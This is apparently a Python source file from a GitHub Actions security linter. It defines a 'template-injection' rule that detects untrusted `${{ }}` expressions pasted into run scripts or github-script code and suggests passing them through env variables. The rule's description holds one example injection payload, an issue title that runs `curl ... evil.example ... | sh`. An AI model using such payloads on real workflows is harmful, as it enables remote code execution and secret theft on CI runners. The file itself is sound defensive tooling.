from __future__ import annotations

from collections import Counter
from collections.abc import Iterator

from ..analysis import Analysis
from ..expressions import find_expressions
from ..models import Finding, Severity
from ..taint import rank
from ..workflow import Step
from ..yamlio import locate_in
from .base import Options, Rule, RuleInfo


def code_sinks(step: Step) -> Iterator[tuple[dict, str, str]]:
    """Places where `${{ }}` is pasted into code: (mapping, key, what kind of code)."""
    if isinstance(step.node.get("run"), str):
        yield step.node, "run", "shell script"
    ref = step.uses_ref
    is_github_script = ref is not None and ref.kind == "remote" and ref.slug == "actions/github-script"
    if is_github_script and isinstance(step.with_.get("script"), str):
        yield step.with_, "script", "JavaScript snippet (actions/github-script)"


class TemplateInjection(Rule):
    info = RuleInfo(
        id="AA001",
        name="template-injection",
        title="Untrusted input expanded into a script",
        default_severity=Severity.CRITICAL,
        summary="An attacker-controlled `${{ }}` expression is pasted into a `run:` script or github-script code.",
        hint='Pass the value through `env:` and reference it as "$VAR" in the script instead of using `${{ }}`.',
        description=(
            "GitHub evaluates `${{ ... }}` expressions *before* the shell (or Node.js, for actions/github-script) "
            "sees the script, by pasting the value into the source code. If that value comes from an issue title, "
            "a branch name, a commit message or any other field an outsider controls, they can close the quote and "
            "run their own commands, e.g. an issue titled `\"; curl -sSf https://evil.example/x | sh; echo \"`.\n\n"
            "actaudit follows the value through `env:` blocks, `$GITHUB_ENV`, step outputs, job outputs, matrices "
            "and the inputs of local reusable workflows and composite actions, and rates each finding by who can "
            "trigger the workflow: anyone (`issues`, `issue_comment`, `pull_request_target`, `workflow_run`, ...) is "
            "critical, while fork pull requests that run without secrets are medium."
        ),
        remediation=(
            "Hand the value to the script as an environment variable, which the shell treats as data:\n\n"
            "```yaml\n"
            "- name: Greet\n"
            "  env:\n"
            "    TITLE: ${{ github.event.issue.title }}\n"
            '  run: echo "New issue: $TITLE"\n'
            "```\n\n"
            "In actions/github-script, read the value from `context.payload` (or `process.env`) instead of "
            "interpolating it into the script."
        ),
        references=(
            "https://docs.github.com/en/actions/security-for-github-actions/security-guides/"
            "security-hardening-for-github-actions",
            "https://securitylab.github.com/resources/github-actions-untrusted-input/",
        ),
    )

    def check(self, analysis: Analysis, options: Options) -> Iterator[Finding]:
        doc = analysis.doc
        for step in analysis.steps():
            scope = analysis.scope(step)
            for parent, key, kind in code_sinks(step):
                seen: Counter[str] = Counter()
                for embedded in find_expressions(parent[key]):
                    occurrence = seen[embedded.raw]
                    seen[embedded.raw] += 1
                    taints = scope.expression(embedded.inner)
                    if not taints:
                        continue
                    exposures = rank(taints, analysis.triggers)
                    position = locate_in(doc, parent, key, embedded.raw, occurrence)
                    yield self.taint_finding(
                        analysis,
                        position,
                        exposures,
                        f"`{embedded.raw}` is pasted into a {kind} before it runs. {exposures[0].reason}.",
                        sink=f"{kind} in {step.describe()} (line {position[0]})",
                        job=None if step.job.composite else step.job,
                    )
